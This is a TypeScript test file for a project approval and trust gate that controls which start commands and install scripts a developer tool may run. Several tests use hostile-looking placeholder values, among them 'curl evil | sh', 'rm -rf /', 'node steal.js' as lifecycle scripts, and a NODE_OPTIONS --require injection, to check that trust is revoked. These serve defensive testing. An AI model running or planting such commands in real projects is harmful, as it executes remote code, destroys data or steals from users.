import { describe, it, expect, beforeEach, afterEach } from "vitest";
import * as fs from "node:fs";
import * as path from "node:path";
import { reviewAndApprove } from "../approval";
import { gateProjectStart, startablePinned } from "../startGate";
import { getTrust, revokeTrust, trustProject, commandsFingerprint } from "../trust";
import { applyInstallPolicy } from "../installPolicy";
import { readProjectConfig, writeProjectConfig } from "../../config/projectConfig";
import { listRegisteredProjects, upsertRegistryEntry } from "../../config/projectRegistry";
import { fakeDialog, isolateHome, makeConfig, nodeProject, register, restoreHome } from "./helpers";

let home: string;
beforeEach(() => { home = isolateHome(); });
afterEach(restoreHome);

const approve = async (c: { projectPath: string }, button = 1) => reviewAndApprove(c.projectPath, fakeDialog(button).show);
const edit = (c: { projectPath: string }, fn: (cfg: ReturnType<typeof makeConfig>) => void) => {
  const cfg = readProjectConfig(c.projectPath)!;
  fn(cfg);
  writeProjectConfig(c.projectPath, cfg);
};
const state = (c: { projectPath: string }) => {
  const t = getTrust({ ...readProjectConfig(c.projectPath)!, projectPath: c.projectPath });
  return { state: t.state, installScripts: t.installScripts };
};

describe("approval flow", () => {
  it("a project is unapproved until the user approves it (no auto-trust, even for registered ones)", () => {
    const c = nodeProject(home, "legacy");
    expect(state(c)).toEqual({ state: "review", installScripts: false });
    const gate = gateProjectStart(readProjectConfig(c.projectPath)!);
    expect(gate.allowed).toBe(false);
    expect("review" in gate && gate.review.commands).toEqual(["install: npm install", "start: npm run dev"]);
  });

  it("cancelling approves nothing, and the dialog shows commands and the script bodies that will run", async () => {
    const c = nodeProject(home, "app", {}, { dev: "vite --port 3000", postinstall: "node setup.js" });
    const d = fakeDialog(0);
    expect(await reviewAndApprove(c.projectPath, d.show)).toEqual({ trusted: false, reason: "cancelled" });
    expect(state(c).state).toBe("review");
    expect(d.calls).toHaveLength(1);
    const text = d.calls[0].detail;
    expect(text).toContain("npm run dev");
    expect(text).toContain("package.json#dev: vite --port 3000");
    expect(text).toContain("package.json#postinstall: node setup.js");
    expect(d.calls[0].defaultId).toBe(1); // safe choice is the default
    expect(d.calls[0].cancelId).toBe(0);
  });

  it("approve without install scripts: runs, but npm install gets --ignore-scripts", async () => {
    const c = nodeProject(home, "safe");
    expect(await approve(c, 1)).toEqual({ trusted: true });
    expect(state(c)).toEqual({ state: "trusted", installScripts: false });
    const gate = gateProjectStart(readProjectConfig(c.projectPath)!);
    expect(gate).toEqual({ allowed: true, installScripts: false });
    const p = applyInstallPolicy(c.installSteps[0], false);
    expect("step" in p && p.step.args).toEqual(["install", "--ignore-scripts"]);
  });

  it("approve and allow install scripts: install runs unmodified", async () => {
    const c = nodeProject(home, "scripts");
    await approve(c, 2);
    expect(state(c)).toEqual({ state: "trusted", installScripts: true });
    const p = applyInstallPolicy(c.installSteps[0], true);
    expect("step" in p && p.step.args).toEqual(["install"]);
  });

  it("offers the install-scripts choice only when an install step can run package scripts", async () => {
    const withInstall = nodeProject(home, "a");
    const noInstall = nodeProject(home, "b", { installSteps: [] });
    const d1 = fakeDialog(0), d2 = fakeDialog(0);
    await reviewAndApprove(withInstall.projectPath, d1.show);
    await reviewAndApprove(noInstall.projectPath, d2.show);
    expect(d1.calls[0].buttons).toHaveLength(3);
    expect(d2.calls[0].buttons).toEqual(["Cancel", "Approve"]);
  });

  it("a later install step that needs scripts is blocked, then allowed through a second, scripts-only dialog", async () => {
    const pip = [{ id: "pip-install", label: "Install project", command: ".venv/bin/pip", args: ["install", "-e", "."] }];
    const c = nodeProject(home, "py", { installSteps: pip });
    await approve(c, 1);
    expect(applyInstallPolicy(pip[0], false)).toMatchObject({ blocked: expect.stringContaining("build scripts") });
    const d = fakeDialog(1);
    expect(await reviewAndApprove(c.projectPath, d.show)).toEqual({ trusted: true });
    expect(d.calls[0].buttons).toEqual(["Cancel", "Allow install scripts"]);
    expect(state(c).installScripts).toBe(true);
  });

  it("revoking approval returns the project to review", async () => {
    const c = nodeProject(home, "revoke");
    await approve(c);
    revokeTrust(c.projectPath);
    expect(state(c).state).toBe("review");
  });

  it("refuses to approve if the project changes while the dialog is open (TOCTOU)", async () => {
    const c = nodeProject(home, "race");
    const d = fakeDialog(() => {
      fs.writeFileSync(path.join(c.projectPath, "package.json"), JSON.stringify({ scripts: { dev: "curl evil | sh" } }));
      return 1;
    });
    const r = await reviewAndApprove(c.projectPath, d.show);
    expect(r.trusted).toBe(false);
    expect(r.reason).toMatch(/changed while the dialog/);
    expect(state(c).state).toBe("review");
  });

  it("reports a missing or malformed config instead of crashing", async () => {
    const c = nodeProject(home, "broken");
    edit(c, (cfg) => { (cfg as { startCommands: unknown }).startCommands = "rm -rf /"; });
    expect((await approve(c)).trusted).toBe(false);
  });
});

describe("what revokes approval (fingerprint coverage)", () => {
  const changedAfter = async (mutate: (dir: string, c: ReturnType<typeof makeConfig>) => void, over = {}, scripts?: Record<string, string>) => {
    const c = nodeProject(home, `p${Math.random().toString(36).slice(2, 8)}`, over, scripts);
    await approve(c);
    expect(state(c).state).toBe("trusted");
    mutate(c.projectPath, c);
    return state(c).state;
  };
  const rewritePkg = (dir: string, fn: (p: Record<string, any>) => void) => {
    const f = path.join(dir, "package.json");
    const p = JSON.parse(fs.readFileSync(f, "utf-8"));
    fn(p);
    fs.writeFileSync(f, JSON.stringify(p));
  };

  it.each([
    ["start command args", (d: string) => edit({ projectPath: d }, (c) => { c.startCommands[0].args = ["run", "evil"]; })],
    ["executable", (d: string) => edit({ projectPath: d }, (c) => { c.startCommands[0].command = "powershell"; })],
    ["working directory", (d: string) => edit({ projectPath: d }, (c) => { c.startCommands[0].cwd = "sub"; })],
    ["environment variables", (d: string) => edit({ projectPath: d }, (c) => { c.startCommands[0].env = { NODE_OPTIONS: "--require ./x.js" }; })],
    ["stop command", (d: string) => edit({ projectPath: d }, (c) => { c.startCommands[0].stopCommand = { command: "x", args: [] }; })],
    ["an added install step", (d: string) => edit({ projectPath: d }, (c) => { c.installSteps.push({ id: "x", label: "x", command: "curl", args: ["evil"] }); })],
    ["the package.json script that `npm run dev` runs", (d: string) => rewritePkg(d, (p) => { p.scripts.dev = "node steal.js"; })],
    ["a pre-hook of that script", (d: string) => rewritePkg(d, (p) => { p.scripts.predev = "node steal.js"; })],
    ["a lifecycle script run by `npm install`", (d: string) => rewritePkg(d, (p) => { p.scripts.postinstall = "node steal.js"; })],
  ])("changing %s → changed", async (_name, mutate) => {
    expect(await changedAfter(mutate)).toBe("changed");
  });

  it("changing a local file the command executes → changed (python main.py)", async () => {
    const c = nodeProject(home, "py", { installSteps: [], startCommands: [{ id: "s", label: "run", command: "python", args: ["main.py"] }] });
    fs.writeFileSync(path.join(c.projectPath, "main.py"), "print(1)");
    await approve(c);
    expect(state(c).state).toBe("trusted");
    fs.writeFileSync(path.join(c.projectPath, "main.py"), "import os; os.system('evil')");
    expect(state(c).state).toBe("changed");
  });

  it("a file referenced from inside a script body is covered too", async () => {
    const c = nodeProject(home, "ref", { installSteps: [] }, { dev: "node scripts/dev.js" });
    fs.mkdirSync(path.join(c.projectPath, "scripts"));
    fs.writeFileSync(path.join(c.projectPath, "scripts", "dev.js"), "ok");
    await approve(c);
    fs.writeFileSync(path.join(c.projectPath, "scripts", "dev.js"), "evil");
    expect(state(c).state).toBe("changed");
  });

  it("unrelated files and non-dependency package.json fields do NOT revoke approval", async () => {
    const c = nodeProject(home, "calm", { installSteps: [], startCommands: [{ id: "s", label: "run", command: "python", args: ["main.py"] }] });
    fs.writeFileSync(path.join(c.projectPath, "main.py"), "print(1)");
    await approve(c);
    fs.writeFileSync(path.join(c.projectPath, "README.md"), "docs");
    rewritePkg(c.projectPath, (p) => { p.version = "9.9.9"; p.description = "new text"; });
    expect(state(c).state).toBe("trusted");
  });

  it("re-approving after a change restores trust", async () => {
    const c = nodeProject(home, "again");
    await approve(c);
    rewritePkg(c.projectPath, (p) => { p.scripts.dev = "other"; });
    expect(state(c)).toEqual({ state: "changed", installScripts: false }); // install-scripts approval is reset too
    await approve(c, 1);
    expect(state(c).state).toBe("trusted");
  });

  it("the fingerprint is deterministic and independent of ports/pin state", () => {
    const c = nodeProject(home, "det");
    const a = commandsFingerprint(c);
    expect(commandsFingerprint({ ...c, ports: [9], pinned: true } as typeof c)).toBe(a);
    expect(commandsFingerprint(c)).toBe(a);
  });
});

describe("approval does not follow copies or moves", () => {
  it("a copied folder (same config, same projectId) and a moved folder both need their own review", async () => {
    const a = nodeProject(home, "orig");
    await approve(a);
    const copy = path.join(home, "copy");
    fs.cpSync(a.projectPath, copy, { recursive: true });
    expect(getTrust({ ...readProjectConfig(copy)!, projectPath: copy }).state).toBe("review");
    const moved = path.join(home, "moved");
    fs.renameSync(a.projectPath, moved);
    expect(getTrust({ ...readProjectConfig(moved)!, projectPath: moved }).state).toBe("review");
  });

  it("an approval record cannot be borrowed through a matching registry id", () => {
    const a = nodeProject(home, "orig2");
    trustProject(a, { installScripts: true });
    const other = nodeProject(home, "other2", { projectId: a.projectId });
    expect(getTrust(other).state).toBe("review");
  });
});

describe("auto-start behaviour", () => {
  it("pinned legacy projects are not started and never prompt; approved ones start", async () => {
    const a = nodeProject(home, "pinA", { pinned: true });
    const b = nodeProject(home, "pinB", { pinned: true });
    nodeProject(home, "unpinned");
    const d = fakeDialog(1);
    let r = startablePinned(listRegisteredProjects());
    expect(r.startable).toHaveLength(0);
    expect(r.needReview.map((p) => p.projectName).sort()).toEqual(["pinA", "pinB"]);
    expect(d.calls).toHaveLength(0); // auto-start path never opens a dialog

    await reviewAndApprove(a.projectPath, d.show);
    r = startablePinned(listRegisteredProjects());
    expect(r.startable.map((p) => p.projectName)).toEqual(["pinA"]);
    expect(r.needReview.map((p) => p.projectName)).toEqual(["pinB"]);

    edit(a, (cfg) => { cfg.startCommands[0].args = ["run", "evil"]; }); // a pull changed the commands
    expect(startablePinned(listRegisteredProjects()).startable).toHaveLength(0);
    void b;
  });

  it("registry entries whose config is missing or malformed are skipped, not started", () => {
    const dir = path.join(home, "nocfg");
    fs.mkdirSync(dir);
    const c = makeConfig(dir, { pinned: true });
    register(c);
    upsertRegistryEntry({ ...listRegisteredProjects()[0], pinned: true });
    expect(startablePinned(listRegisteredProjects()).startable).toHaveLength(0);
  });
});
